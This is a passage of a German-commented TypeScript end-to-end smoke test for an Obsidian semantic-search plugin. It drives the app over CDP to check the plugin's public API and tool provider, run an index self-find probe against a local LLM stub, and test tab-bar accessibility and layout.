    console.log(`  (Oberflächensprache: ${uiLang} — Embedding „${L.active}" / „${L.unreachable}", Chat (Kit) „${LK.active}" / „${LK.unreachable}")\n`);

    // Bis hierher galten die Adressen aus der data.json, und ohne das Umschalten darunter gälten sie bis zum Ende des Laufs.
    if (vault !== STAGING_VAULT) {
      unmeasured(START_PUNKT, `gilt nur im Staging-Vault „${STAGING_VAULT}“, dieser Lauf misst „${vault}“`);
    } else {
      const start = await main.evaluate<{ urls: string[]; versuche: number }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { urls: [...p.settings.embeddingEndpoints, ...p.settings.chatEndpoints].map((e) => e.url), versuche: p.embedCounter.snapshot().reduce((n, x) => n + x.requests, 0) };
      `);
      const fixture = JSON.parse(readFileSync(join(cwd(), "docs/images/fixture/plugin/settings.json"), "utf8")) as StagingSettings;
      const echt = await echteAdressen(start.urls, fixture);
      record(START_PUNKT, start.urls.length > 0 && echt.length === 0, `echt oder antwortend: ${echt.length > 0 ? `${echt.join(", ")} (Vault mit \`npm run fresh-vault\` neu bauen)` : "keine"}; ${start.urls.length} Zeilen, bis hierher ${start.versuche} Einbettungen versucht`);
    }

    // Stub-Lage (Welle 20, B1): Ab hier geht keine Anfrage an die Fixture-Endpunkte (:1234/:11434, LM-Regel).
    // Die jeweils erste Zeile beider Listen zeigt auf den zentralen LLM-Stub, die zweite bleibt der tote Port der Fixture
    // (:11435/:1235). Dadurch sind Zeilenzustaende, Schluessel, Modell-Weg und Anfrage-Koerper messbar; was das ECHTE
    // Modell braucht (Anfrage-Vektoren des Index), bleibt "nichts gemessen" mit diesem Grund.
    if (!nur || MIT_STUB_LAGE.some((s) => nur.has(s))) {
      const modelle = await main.evaluate<{ emb: string; chat: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        return { emb: p.settings.embeddingEndpoints[0]?.model || "", chat: p.settings.chatEndpoints[0]?.model || "" };
      `);
      // Anfrage-Vektor des Stubs: der gespeicherte Vektor EINER indexierten Notiz (dieselbe Dimension, gleiche Normierung),
      // damit die Kontextsuche des Chats Treffer hat. Mit einem Phantasie-Vektor fände sie keine, und der Chat-Punkt
      // würde am Stub rot statt am Plugin. Er sagt nichts über die Semantik (siehe die beiden Punkte mit Anfrage-Vektor).
      const stubVektor = await main.evaluate<number[] | null>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const f = p.index ? app.vault.getMarkdownFiles().find((x) => p.index.vectorFor(x.path)) : null;
        return f ? Array.from(p.index.vectorFor(f.path)) : null;
      `);
      const stubLageVektor = stubVektor ?? Array.from({ length: 256 }, () => 0.0625);
      stubLage = await startLlmStub({
        models: [modelle.emb, modelle.chat].filter((m) => m !== ""),
        embeddings: { vektor: stubLageVektor },
        lmStudioV1: true,
      });
      stubLageSaved = await main.evaluate<{ emb: unknown; chat: unknown }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const gesichert = { emb: JSON.parse(JSON.stringify(p.settings.embeddingEndpoints)), chat: JSON.parse(JSON.stringify(p.settings.chatEndpoints)) };
        if (p.settings.embeddingEndpoints[0]) p.settings.embeddingEndpoints[0].url = ${JSON.stringify(stubLage.url)};
        if (p.settings.chatEndpoints[0]) {
          p.settings.chatEndpoints[0].url = ${JSON.stringify(stubLage.url)};
          // Ein Schluessel an der Chat-Zeile 1: erst damit tragen die Zeilen das Schluessel-Icon (Punkt "Warn-/Schluessel-Icons").
          // Er wandert beim Aufloesen in den Schluesselbund und wird im finally dort geleert; die Fixture-Datei bekommt ihn nie zurueck.
          p.settings.chatEndpoints[0].apiKey = "stub-lage-schluessel";
        }
        await p.saveSettings();
        await p.resolveAndReconnectChat();
        await p.resolveAndReconnectEmbedder();
        // Erst NACH dem Umschalten auf den Stub fortsetzen: ein Rest-Zustand der Pause (der letzte Lauf lässt sie stehen) darf
        // nie gegen die echten Fixture-Endpunkte aufgelöst werden.
        p.setEmbeddingPaused(false);
        return gesichert;
      `);
      console.log(`  (Stub-Lage: beide Listen zeigen mit Zeile 1 auf ${stubLage.url}, Zeile 2 bleibt der tote Fixture-Port)\n`);
    }

    const MGR = "llm-endpoint-manager";
    const MGR_MODEL = "w8-manager-modell";
    const MGR_EMB_MODEL = "w8-fremdes-embedding-modell";

    // Die Sektionen 0 bis 9 laufen nur im vollen Lauf; `--only` springt zu 7e2/7e3.
    vorlauf: {
    if (nur) break vorlauf;
    // --- 0. Plugin-API für Fremdplugins ------------------------------------
    // Der Aufruf läuft über CDP im Renderer, also exakt auf dem Weg, den ein anderes
    // Obsidian-Plugin nimmt (`app.plugins.plugins[id].api`) — nicht über internen Code.
    // Genau das können Unit-Tests strukturell nicht: dass der Vertrag am echten
    // Plugin-Objekt hängt und über die Renderer-Grenze JSON-tauglich ankommt.
    const probe = await main.evaluate<ApiProbe>(`
      const api = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].api;
      if (!api) return { present: false };
      const status = api.status();
      // Voraussetzung selbst herstellen statt sie zu hoffen (REGISTRY-Falle 11): eine
      // Notiz suchen, die WIRKLICH im Index steht. Irgendeine zu raten macht den
      // Prüfpunkt falsch-rot, sobald die erste Datei eine leere Ordner-Notiz ist.
      let related = null, relatedPath = null;
      for (const f of app.vault.getMarkdownFiles().slice(0, 200)) {
        const r = await api.related(f.path);
        if (r.ok || r.reason !== "not-indexed") { related = r; relatedPath = f.path; break; }
      }
      const search = await api.search("Notiz");
      // Werkzeug-Anbieter (Branch feat/tool-provider): dieselbe Renderer-Grenze wie oben.
      const tools = typeof api.tools === "function" ? api.tools() : null;
      const toolExec = typeof api.executeTool === "function" && relatedPath
        ? await api.executeTool("related_notes", { path: relatedPath }) : null;
      const toolBad = typeof api.executeTool === "function" ? await api.executeTool("nope", {}) : null;
      return {
        tools, toolExec, toolBad,
        present: true,
        apiVersion: api.apiVersion,
        providerVersion: api.version,
        keys: Object.keys(api).sort(),
        status,
        statusIsSync: !(status && typeof status.then === "function"),
        related, relatedPath, search,
        serialisable: JSON.stringify({ status, related, search }).length > 0,
      };
    `);

    record("Plugin-API hängt am Plugin-Objekt und nennt ihre Version",
      probe.present && probe.apiVersion === 1, `apiVersion ${String(probe.apiVersion)}`);
    // Regressionsschutz gegen ein spaeteres `this.api = this.facade`: der externe Vertrag
    // darf NICHT readNote/embedQuery/searchVector tragen (Dateizugriff und Vektor-Interna).
    // Seit 0.32.0 kommen `proposeLinks`/`applyLink` dazu (Integrator, Spec 2026-09-07 §8) —
    // additiv, apiVersion bleibt 1. Die Liste bleibt vollstaendig aufgezaehlt, damit eine
    // versehentliche Ausweitung (etwa `this.api = this.facade`) weiter auffaellt.
    // Auf dem Branch feat/tool-provider: NICHT mehr „exakt diese Schluessel" (das ist auf `main`
    // der API-Schutz), sondern „mindestens diese, dazu tools/executeTool, und nie die Interna".
    const apiKeys = probe.keys ?? [];
    const apiPflicht = ["apiVersion", "applyLink", "executeTool", "proposeLinks", "related", "search", "status", "tools", "version"];
    const apiVerboten = ["readNote", "embedQuery", "searchVector"];
    record("Fläche trägt mindestens status/search/related/proposeLinks/applyLink und tools/executeTool, keine Interna",
      apiPflicht.every(k => apiKeys.includes(k)) && !apiVerboten.some(k => apiKeys.includes(k)),
      apiKeys.join(", "));
    const toolNames = (probe.tools ?? []).map(d => d.name);
    record("tools() liefert search und related als Definitionen, executeTool() antwortet als Wert",
      JSON.stringify(toolNames) === JSON.stringify(["semantic_search", "related_notes", "note_links", "orphan_notes", "central_notes"])
        && (probe.tools ?? []).every(d => d.writes === false && d.parameters?.type === "object")
        && probe.toolExec?.ok === true && (probe.toolBad as { reason?: string } | null)?.reason === "unknown-tool",
      `tools ${toolNames.join(", ")} · related_notes ok=${String(probe.toolExec?.ok)} · unbekannt → ${String((probe.toolBad as { reason?: string } | null)?.reason)}`);
    record("Der Anbieter besteht den Wirts-Guard des Kits (version, tools, executeTool)",
      probe.providerVersion === 1 && apiKeys.includes("tools") && apiKeys.includes("executeTool")
        && (probe.tools ?? []).every(d => typeof d.name === "string" && typeof d.description === "string" && typeof d.writes === "boolean"),
      `version ${String(probe.providerVersion)} · ${(probe.tools ?? []).length} Definitionen mit name/description/writes`);
    record("status() ist synchron und meldet einen Index",
      probe.statusIsSync === true && probe.status?.indexed === true && (probe.status?.noteCount ?? 0) > 0,
      `indexed=${String(probe.status?.indexed)} · ${probe.status?.noteCount ?? 0} Notizen`);
    // Regressionsschutz für den Abnahme-Befund vom 2026-09-07: der Kit-Merge kopiert unbekannte
    // Schlüssel aus data.json, die Migration lief deshalb bei jedem Start erneut und füllte ein
    // bewusst geleertes Zeilen-Modell wieder auf. Die pure Hälfte (`stripLegacyGlobalModels`)
    // ist unit-getestet; dass sie in `onload` an der richtigen Stelle läuft, sieht nur dieser Punkt.
    const legacyKeys = await main.evaluate<string[]>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      // Seit Welle 14 zaehlen die vier Sampling-Regler dazu (chatTemperature, suppressThinking,
      // smartApplyTemperature, smartApplySuppressThinking): sie gehen in den Block request auf.
      return ["embeddingModel","chatModel","chatTemperature","suppressThinking","smartApplyTemperature","smartApplySuppressThinking"].filter(k => k in p.settings);
    `);
    record("Keine Alt-Schlüssel des globalen Modells und der Sampling-Regler in den Einstellungen",
      legacyKeys.length === 0,
      legacyKeys.length === 0 ? "Alt-Schlüssel: keine" : `Alt-Schlüssel: ${legacyKeys.join(", ")}`);
    record("related() liefert Treffer für eine indexierte Notiz",
      probe.related?.ok === true && (probe.related.hits?.length ?? 0) > 0,
      `${probe.relatedPath ?? "(keine Notiz geprüft)"} → ${probe.related?.ok ? `${probe.related.hits?.length ?? 0} Treffer` : `reason=${String(probe.related?.reason)}`}`);
    record("Rückgaben überstehen die Renderer-Grenze (JSON-tauglich)",
      probe.serialisable === true, "kein TypedArray, keine Klasseninstanz");
    // Falle 16 der REGISTRY: ein Prüfpunkt, der nur den Fehlerfall anfasst, beweist nichts.
    // search() braucht den Embedding-Endpunkt — ist er tot, ist "offline" die RICHTIGE
    // Antwort und kein Befund. Dann übersprungen statt falsch-grün oder falsch-rot.
    if (stubLage) {
      unmeasured("search() liefert semantische Treffer", "Stub-Lage: der Anfrage-Vektor kommt vom Stub, nicht vom Embedding-Modell (LM-Regel) — Treffer sagen nichts über die Semantik");
    } else if (probe.search?.ok) {
      record("search() liefert semantische Treffer", (probe.search.hits?.length ?? 0) > 0,
        `${probe.search.hits?.length ?? 0} Treffer`);
    } else if (probe.search?.reason === "offline") {
      unmeasured("search() liefert semantische Treffer", "Embedding-Endpunkt nicht erreichbar (korrekte Antwort, aber der Erfolgsfall bleibt ungeprüft)");
    } else {
      record("search() liefert semantische Treffer", false, `reason=${String(probe.search?.reason)}`);
    }

    // --- 0a. Selbstfindungs-Probe (Index-Zuordnung) -------------------------
    // WARUM DIESER PRUEFPUNKT EXISTIERT: am 2026-08-30 trug der Arbeits-Vault einen Index,
    // dessen Vektormatrix zu einer aelteren, kuerzeren Pfadliste gehoerte — jede Zeile war um
    // 4 bis 29 Positionen verschoben, ~79 % der Notizen lieferten damit die Aehnlichkeit einer
    // FREMDEN Notiz. Kein bestehender Waechter konnte das sehen: CRC32 gruen, count plausibel,
    // Byte-Guard zufrieden, `status()` meldete `indexed: true`, und die Scores sahen mit
    // 0.85–0.92 vertrauenswuerdiger aus als ein gesunder Index. Der Schaden war nur daran zu
    // erkennen, dass eine Notiz sich ueber ihren EIGENEN Wortlaut nicht mehr fand.
    //
    // Die Probe ist bewusst auf kurze Notizen beschraenkt: unter der Chunk-Grenze (800 Zeichen)
    // ist die Notiz genau EIN Chunk, ihr Index-Vektor also das Embedding genau dieses Textes.
    // Damit ist Rang 0 die einzig richtige Antwort und der Prueflings-Erwartungswert steht
    // VORHER fest (LESSON local-image-generator 2026-08-23) — bei langen Notizen mischt die
    // mean-Aggregation mehrere Chunks und ein Rang > 0 waere legitim.
    // Mutation und Wartephase TRENNEN (Dach-AGENTS.md, Umbau-Muster `paperless-storage:201`):
    // die Probe macht bis zu sechs `search()`-Aufrufe, jeder embeddet seine Query ueber den
    // Endpunkt. Unter Last dauert einer 5–8 s (gemessen 2026-09-03: neun fremde Verbindungen an
    // Ollama), sechs davon in EINEM `evaluate` sprengen die 30-s-Grenze von `Cdp.send` — der
    // Lauf brach mit „Zeitueberschreitung: Runtime.evaluate" ab, ohne dass am Prueffling etwas
    // fehlte. Deshalb: im Renderer STARTEN und das Ergebnis ablegen, auf der Node-Seite pollen.
    await main.evaluate(`
      window.__vaultRagSelfFind = null;
      (async () => {
      const api = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].api;
      if (!api) { window.__vaultRagSelfFind = { present: false, tried: [], offline: false }; return; }
      const strip = (t) => t.replace(/^---\\s*\\n[\\s\\S]*?\\n---\\s*\\n/, "").trim();
      // Voraussetzung selbst herstellen (REGISTRY-Falle 11): nur Notizen nehmen, die WIRKLICH
      // im Index stehen. related() ist dafuer der billige Test — es rechnet offline auf dem
      // Index und braucht keinen Embedding-Endpunkt.
      const cands = [];
      for (const f of app.vault.getMarkdownFiles()) {
        if (cands.length >= 6) break;
        let body;
        try { body = strip(await app.vault.cachedRead(f)); } catch (e) { continue; }
        if (body.length <= 200 || body.length > 800) continue;
        const r = await api.related(f.path);
        if (!r.ok && r.reason === "not-indexed") continue;
        cands.push({ path: f.path, query: body.slice(0, 300) });
      }
      const tried = [];
      let offline = false;
      for (const c of cands) {
        const res = await api.search(c.query);
        if (!res.ok) { if (res.reason === "offline") offline = true; continue; }
        const hits = res.hits ?? [];
        const rank = hits.findIndex(h => h.path === c.path);
        tried.push({ path: c.path, rank, top: hits[0] ? hits[0].path : null });
      }
      window.__vaultRagSelfFind = { present: true, tried, offline };
      })().catch(e => { window.__vaultRagSelfFind = { present: true, tried: [], offline: false, error: String(e) }; });
      return true;
    `);
    const selfFind = await pollUntil<SelfFindProbe & { error?: string }>(main,
      `return window.__vaultRagSelfFind;`, 240_000, 2_000)
      ?? { present: true, tried: [], offline: false, error: "Probe nach 240 s ohne Ergebnis — Embedding-Endpunkt unter Last?" };

    if (stubLage) {
      unmeasured("Notizen finden sich ueber ihren eigenen Wortlaut", "Stub-Lage: der Anfrage-Vektor kommt vom Stub, nicht vom Embedding-Modell (LM-Regel) — Rang 0 ist nur mit dem echten Modell zu belegen");
    } else if (selfFind.error) {
      record("Notizen finden sich ueber ihren eigenen Wortlaut", false, selfFind.error);
    } else if (!selfFind.present) {
      record("Notizen finden sich ueber ihren eigenen Wortlaut", false, "Plugin-API nicht erreichbar");
    } else if (selfFind.offline || selfFind.tried.length === 0) {
      // Falle 16 der REGISTRY: ohne Embedding-Endpunkt ist "keine Antwort" die RICHTIGE
      // Antwort und kein Befund — dann uebersprungen statt falsch-gruen oder falsch-rot.
      unmeasured("Notizen finden sich ueber ihren eigenen Wortlaut", "kein Embedding-Endpunkt oder keine kurze indexierte Notiz gefunden");
    } else {
      const hit = selfFind.tried.filter(t => t.rank === 0);
      // Schwelle statt Perfektion: zwei Notizen mit (fast) gleichem Wortlaut duerfen sich
      // gegenseitig verdraengen. Ein VERSCHOBENER Index faellt damit trotzdem sicher auf —
      // dort lag die Trefferquote bei 20 %, nicht bei 80 %.
      const ok = hit.length >= Math.max(1, selfFind.tried.length - 1);
      const misses = selfFind.tried.filter(t => t.rank !== 0)
        .map(t => `${t.path.split("/").pop()}: Rang ${t.rank} (statt ihrer steht ${t.top ? t.top.split("/").pop() : "nichts"} vorn)`);
      record("Notizen finden sich ueber ihren eigenen Wortlaut",
        ok, `${hit.length}/${selfFind.tried.length} auf Rang 0${misses.length ? " · " + misses.join(" · ") : ""}`);
    }

    // --- 0b. Hub-Tab-Leiste (obsidian-kit buildHubInto) ---------------------
    // Was hier gemessen wird, kann vitest strukturell nicht: das node-Env hat kein Layout,
    // also auch keinen Zeilenumbruch. Genau dafuer existiert dieser Treiber. Die ARIA-Rollen
    // sind mit Kit 0.27.0 neu — die lokale Fassung setzte keinerlei Attribute.
    const hub = await main.evaluate<HubProbe>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      await p.openHub("related");
      // Warten statt Sofortabfrage: die View baut ihren Inhalt in onOpen, das nach dem Reveal
      // noch ausstehen kann.
      for (let i = 0; i < 40 && !document.querySelector(".okit-hub-root"); i++) {
        await new Promise(r => setTimeout(r, 250));
      }
      const root = document.querySelector(".okit-hub-root");
      if (!root) return { present: false };
      const tabs = [...root.querySelectorAll(".okit-hub-tab")];
      return {
        present: true,
        tablist: root.querySelector(".okit-hub-tabs")?.getAttribute("role") ?? null,
        count: tabs.length,
        selected: tabs.filter(t => t.getAttribute("aria-selected") === "true").length,
        // Roving tabindex: genau der aktive Tab ist per Tab-Taste erreichbar, der Rest per Pfeil.
        focusable: tabs.filter(t => t.getAttribute("tabindex") !== "-1").length,
        controls: tabs.every(t => {
          const id = t.getAttribute("aria-controls");
          return !!id && !!document.getElementById(id);
        }),
      };
    `);
    record("Hub rendert die Kit-Grammatik", hub.present, hub.present ? ".okit-hub-root vorhanden" : "kein .okit-hub-root im angehängten Fenster nach 10 s — hängt der Treiber an einem Pop-out (workspace.json → floating) oder ist das Plugin nicht aktiv?");
    record("Tab-Leiste ist eine ARIA-Tabliste", hub.tablist === "tablist", `role="${hub.tablist ?? "(fehlt)"}" · ${hub.count} Tabs`);
    record("Genau ein Tab ist als ausgewaehlt gemeldet", hub.selected === 1, `${hub.selected} von ${hub.count} mit aria-selected=true`);
    record("Roving tabindex: nur der aktive Tab ist tabbar", hub.focusable === 1, `${hub.focusable} von ${hub.count} tabbar`);
    record("Jeder Tab zeigt auf ein existierendes Panel", hub.controls === true, "aria-controls aufloesbar");

    // Der eigentliche Layout-Beleg: bricht die Leiste bei schmaler Sidebar um, statt die Tabs
    // unlesbar zu stauchen? Das kann vitest nicht — node hat kein Layout.
    //
    // Die Breite wird ueber `rightSplit.setSize()` gesetzt, NICHT ueber `style.width` am
    // `.workspace-leaf`: gemessen 2026-08-27 ist das Leaf nicht breitenbestimmend, die Zahlen
    // blieben von 1000px bis 140px unveraendert. Ein Pruefpunkt, dessen Mutation nicht wirkt,
    // ist gruen oder rot ohne etwas zu belegen — die teurere Variante ist hier die einzige.
    //
    // Mutation und Wartephase getrennt (Muster: paperless-storage/scripts/gui-smoke.ts:201):
    // ein `waitFor` IM Renderer liefe gegen den 30-s-Abbruch von `Cdp.send`.
    const WIDE = 420, NARROW = 240;
    // ⚠️ Der Guard `Math.abs(breite - soll) > 8 -> null` ist load-bearing, nicht defensiv:
    // `pollUntil` kehrt beim ersten TRUTHY Wert zurueck, und ein Objektliteral ist immer truthy.
    // Ohne ihn misst der Poll den Zustand VOR `setSize` und kehrt sofort damit zurueck — der
    // Punkt war am 2026-09-04 deshalb rot, mit „560px (ist 300px) / 240px (ist 300px)": zweimal
    // dieselbe Breite, also eine Mutation, die nie ankam. Isoliert nachgemessen liefert dasselbe
    // Plugin 560px -> 1 Zeile und 240px -> 2 Zeilen, der Punkt ist also inhaltlich gruen.
    // (Verwandt und schon bekannt: eine EINGEKLAPPTE Sidebar ignoriert `setSize` ganz — der
    // Guard faengt jetzt beide Faelle, statt nur den einen zu kommentieren.)
    const TAB_ROWS = (soll: number): string => `
      const root = document.querySelector(".okit-hub-root");
      if (!root) return null;
      const breite = Math.round(root.getBoundingClientRect().width);
      if (Math.abs(breite - ${soll}) > 8) return null;   // Mutation noch nicht angekommen
      const tabs = [...document.querySelectorAll(".okit-hub-tab")];
      const sichtbar = tabs.filter(t => getComputedStyle(t).display !== "none");
      // Nur SICHTBARE Tabs zählen: ein ausgeblendeter Tab (is-overflow) hat top 0 und machte aus einer Zeile zwei (so war der alte Punkt grün, ohne etwas zu belegen).
      const boxen = sichtbar.map(t => t.getBoundingClientRect());
      const leiste = document.querySelector(".okit-hub-tabs").getBoundingClientRect();
      const mehr = document.querySelector(".okit-hub-more");
      const aktiv = tabs.find(t => t.classList.contains("is-active"));
      return { zeilen: new Set(boxen.map(b => Math.round(b.top))).size, ueberlauf: boxen.some(b => b.right > leiste.right + 1),
               breite, gesamt: tabs.length, sichtbar: sichtbar.length, versteckt: tabs.length - sichtbar.length,
               mehrKnopf: !!mehr && !mehr.classList.contains("is-hidden"), aktivSichtbar: !!aktiv && sichtbar.includes(aktiv) };
    `;
    interface TabZeilen { zeilen: number; ueberlauf: boolean; breite: number; gesamt: number; sichtbar: number; versteckt: number; mehrKnopf: boolean; aktivSichtbar: boolean }
    const KEINE: TabZeilen = { zeilen: 0, ueberlauf: false, breite: 0, gesamt: 0, sichtbar: 0, versteckt: 0, mehrKnopf: false, aktivSichtbar: false };
    const rowsAfter = async (px: number): Promise<TabZeilen> => {
      await main.evaluate(`app.workspace.rightSplit.setSize(${px}); return true;`);
      let r = await pollUntil<TabZeilen>(main, TAB_ROWS(px), 5000, 200);
      // Die Breite ist angekommen, die Verteilung auf Leiste und Menü folgt erst mit dem ResizeObserver (ein Zeichenschritt später): auf sie warten.
      if (r) r = (await pollUntil<TabZeilen>(main, TAB_ROWS(px).replace("return { zeilen:", "if (boxen.some(b => b.right > leiste.right + 1)) return null;\n      return { zeilen:"), 3000, 200)) ?? r;
      // Kommt hier null zurueck, ist die Breite nie angekommen. Die 0 im Detailtext ist dann das
      // Signal „Mutation wirkungslos" — nicht „Hub ist 0 breit" (CORE-TEST-14).
      return r ?? KEINE;
    };
    // Der Hub kann vom Nutzer auch links oder im Hauptbereich liegen — dann greift setSize
    // auf den falschen Split und der Punkt maesse Phantome. Lieber ueberspringen als luegen.
    const inRight = await main.evaluate<boolean>(`
      return !!app.workspace.rightSplit?.containerEl?.contains(document.querySelector(".okit-hub-root"));
    `);
    if (!inRight) {
      for (const n of ["Tab-Leiste bleibt bei schmaler Sidebar einzeilig, der Rest liegt hinter dem Menü-Knopf", "Kein Tab rutscht aus der Leiste heraus", "Ein über das Menü gewählter Tab rückt in die Zeile und bleibt sichtbar"] as const) unmeasured(n, "Hub liegt nicht in der rechten Sidebar");
    } else {
      // Die Breite ist eine Einstellung des Nutzers — vorher merken, im finally zurueckgeben.
      const userWidth = await main.evaluate<number>(`
        return app.workspace.rightSplit.size;
      `);
      // Voraussetzung herstellen (REGISTRY-Falle 11): eine EINGEKLAPPTE Sidebar ignoriert
      // `setSize` — der Hub blieb 24 px breit, beide Breiten meldeten 2 Zeilen, der Punkt war
      // rot ohne Befund (frisches Profil, 2026-09-03). Vorher ausklappen, nachher zurueck.
      const wasCollapsed = await main.evaluate<boolean>(`
        const rs = app.workspace.rightSplit;
        if (rs.collapsed) { rs.expand(); return true; }
        return false;
      `);
      let wide = KEINE, narrow = KEINE;
      let menu: { geoeffnet: boolean; gewaehlt: string | null; aktiv: string | null; sichtbar: boolean } | null = null;
      try {
        wide = await rowsAfter(WIDE);
        narrow = await rowsAfter(NARROW);
        if (narrow.breite > 0 && narrow.mehrKnopf) {
          // Den letzten Tab über das Menü wählen: er muss aktiv UND sichtbar sein (der letzte sichtbare davor fällt ins Menü).
          menu = await main.evaluate<{ geoeffnet: boolean; gewaehlt: string | null; aktiv: string | null; sichtbar: boolean }>(`
            const tabs = [...document.querySelectorAll(".okit-hub-tab")];
            const ziel = tabs[tabs.length - 1];
            if (getComputedStyle(ziel).display !== "none") return { geoeffnet: false, gewaehlt: null, aktiv: null, sichtbar: true };
            const name = ziel.textContent.trim();
            // Unter macOS öffnet Obsidian ein natives Menü, das nicht im DOM steht: für die Messung davor ausschalten (rechtsklickMenue der Brücke, gemessen 2026-10-28), danach zurück.
            const nativ = app.vault.getConfig("nativeMenus");
            app.vault.setConfig("nativeMenus", false);
            document.querySelector(".okit-hub-more").click();
            await new Promise(r => setTimeout(r, 600));
            const eintraege = [...document.querySelectorAll(".menu .menu-item")];
            const eintrag = eintraege.find(e => e.textContent.trim() === name);
            if (!eintrag) { app.vault.setConfig("nativeMenus", nativ === undefined ? true : nativ); document.body.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true })); return { geoeffnet: eintraege.length > 0, gewaehlt: null, aktiv: null, sichtbar: false }; }
            eintrag.click();
            app.vault.setConfig("nativeMenus", nativ === undefined ? true : nativ);
            await new Promise(r => setTimeout(r, 800));
            const aktiv = [...document.querySelectorAll(".okit-hub-tab")].find(t => t.classList.contains("is-active"));
            return { geoeffnet: true, gewaehlt: name, aktiv: aktiv ? aktiv.textContent.trim() : null, sichtbar: !!aktiv && getComputedStyle(aktiv).display !== "none" && aktiv.getBoundingClientRect().right <= document.querySelector(".okit-hub-tabs").getBoundingClientRect().right + 1 };
          `);
          // Zurück auf den ersten Tab, damit die folgenden Punkte im Ausgangszustand laufen.
          await main.evaluate(`document.querySelector(".okit-hub-tab")?.click(); return true;`).catch(() => undefined);
        }
      } finally {
        await main.evaluate(`
          app.workspace.rightSplit.setSize(${userWidth});
          if (${wasCollapsed}) app.workspace.rightSplit.collapse();
          return true;
        `).catch(() => { console.log("  ! Sidebar-Breite konnte nicht zurückgesetzt werden"); });
      }
      // Die GEMESSENE Breite steht mit im Detail: wirkt die Mutation nicht, sieht man es hier,
      // statt einen Layout-Defekt im Plugin zu suchen (CORE-TEST-14).
      // Die schmale Breite trägt die Aussage (240 px kommen an, gemessen); die weite ist Beigabe: das Fenster (1024 px) klemmt die Seitenleiste, setSize(420) kam in zwei Läufen nicht an („ist 0px“).
      // Messlage (Task „Tab-Leiste bei 240 px“): meldet der ResizeObserver überhaupt, und ist das Fenster sichtbar? Ein eigener Beobachter an derselben Leiste beantwortet das.
      const lage = await main.evaluate<string>(`
        const bar = document.querySelector(".okit-hub-bar") ?? document.querySelector(".okit-hub-tabs");
        if (!bar) return "keine Leiste";
        let gemeldet = 0; const o = new ResizeObserver(() => { gemeldet++; }); o.observe(bar);
        await new Promise(r => setTimeout(r, 500)); o.disconnect();
        return "Dokument " + document.visibilityState + " · Fenster " + window.innerWidth + " px · Leiste " + bar.clientWidth + " px · ResizeObserver " + (gemeldet > 0 ? "meldet" : "STUMM");
      `).catch((e) => String(e));
      if (narrow.breite === 0) {
        for (const n of ["Tab-Leiste bleibt bei schmaler Sidebar einzeilig, der Rest liegt hinter dem Menü-Knopf", "Kein Tab rutscht aus der Leiste heraus"] as const)
          unmeasured(n, `Sidebar-Breite nicht angekommen: ${NARROW}px (ist ${narrow.breite}px)`);
      } else {
        const weit = wide.breite > 0 ? `${WIDE}px (ist ${wide.breite}px): ${wide.zeilen} Zeile · ${wide.sichtbar} sichtbar + ${wide.versteckt} im Menü` : `${WIDE}px: nicht angekommen (Beigabe)`;
        record("Tab-Leiste bleibt bei schmaler Sidebar einzeilig, der Rest liegt hinter dem Menü-Knopf",
          narrow.zeilen === 1 && narrow.versteckt > 0 && narrow.mehrKnopf && narrow.sichtbar + narrow.versteckt === narrow.gesamt && narrow.aktivSichtbar,
          `${NARROW}px (ist ${narrow.breite}px): ${narrow.zeilen} Zeile · ${narrow.sichtbar} sichtbar + ${narrow.versteckt} im Menü von ${narrow.gesamt} · Knopf ${narrow.mehrKnopf ? "da" : "fehlt"} · aktiver Tab ${narrow.aktivSichtbar ? "sichtbar" : "NICHT sichtbar"} · ${weit} · ${lage}`);
        record("Kein Tab rutscht aus der Leiste heraus",
          !narrow.ueberlauf && (wide.breite === 0 || (!wide.ueberlauf && wide.zeilen === 1)),
          `kein horizontaler Überlauf (${NARROW}px${wide.breite > 0 ? ` und ${wide.breite}px` : ""}) · ${lage}`);
      }
      if (menu === null) unmeasured("Ein über das Menü gewählter Tab rückt in die Zeile und bleibt sichtbar", "kein Menü-Knopf in der schmalen Leiste");
      else if (!menu.geoeffnet) unmeasured("Ein über das Menü gewählter Tab rückt in die Zeile und bleibt sichtbar", "der letzte Tab war schon sichtbar oder das Menü steht nicht im DOM");
      else record("Ein über das Menü gewählter Tab rückt in die Zeile und bleibt sichtbar", menu.gewaehlt !== null && menu.aktiv === menu.gewaehlt && menu.sichtbar,
        `gewählt „${menu.gewaehlt ?? "—"}“ · aktiv „${menu.aktiv ?? "—"}“ · sichtbar ${menu.sichtbar}`);
    }

    // Seit dem Kit mit Sprungmenü ist „jump“ die Vorgabe; die Punkte lesen die Unterseiten-Fassung.
    await main.evaluate(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; p.settings.settingsLayout = "pages"; await p.saveSettings(); return true;`);
    // --- 0. Unterseiten-Navigation der Übersicht, VOR dem Flachlegen ---------
    {
      const eins = await oeffnePluginEinstellungen(main, PLUGIN_ID);
      try {
        const oben = eins.lage;
        const seite = await oeffneBereich(eins.sicht, FESTE_BEREICHE.verbindung);
        const zurueck = await zurUebersicht(eins.sicht);
        record(UNTERSEITE_PUNKT,
          oben.art === "uebersicht" && seite.art === "unterseite" && seite.zeilen.length > 0 && zurueck.art === "uebersicht",
          `oben ${oben.art} · Unterseite „${seite.seite}“ (${seite.art}) mit ${seite.zeilen.length} Zeilen: ${seite.zeilen.slice(0, 4).join(", ")} · zurück ${zurueck.art}`);
      } finally {
        await eins.schliessen();
      }
    }

    // --- 1./2. Einstellungen öffnen, Zeilen lesen ---------------------------
    // Öffnen über das Hauptfenster (dort lebt `app`), lesen im Einstellungs-Fenster
    // (dort lebt das DOM). Seit 1.13 sind das zwei getrennte Targets.
    await openSettings(main);
    settings = await attachTo("settings", port, vault);
    if (!settings) throw new Error(`Kein Einstellungen-Fenster auf Port ${port} gefunden — hat sich die Seite geöffnet?`);
    await settings.send("Page.bringToFront");
    // Hilfe-Zeile (UI-STANDARD §8): erste gezeichnete Zeile im Tab, mit Text-Knopf und bug-Icon.
    // Geklickt wird nicht — ein Klick oeffnet den System-Browser; die URLs prueft der Unit-Test.
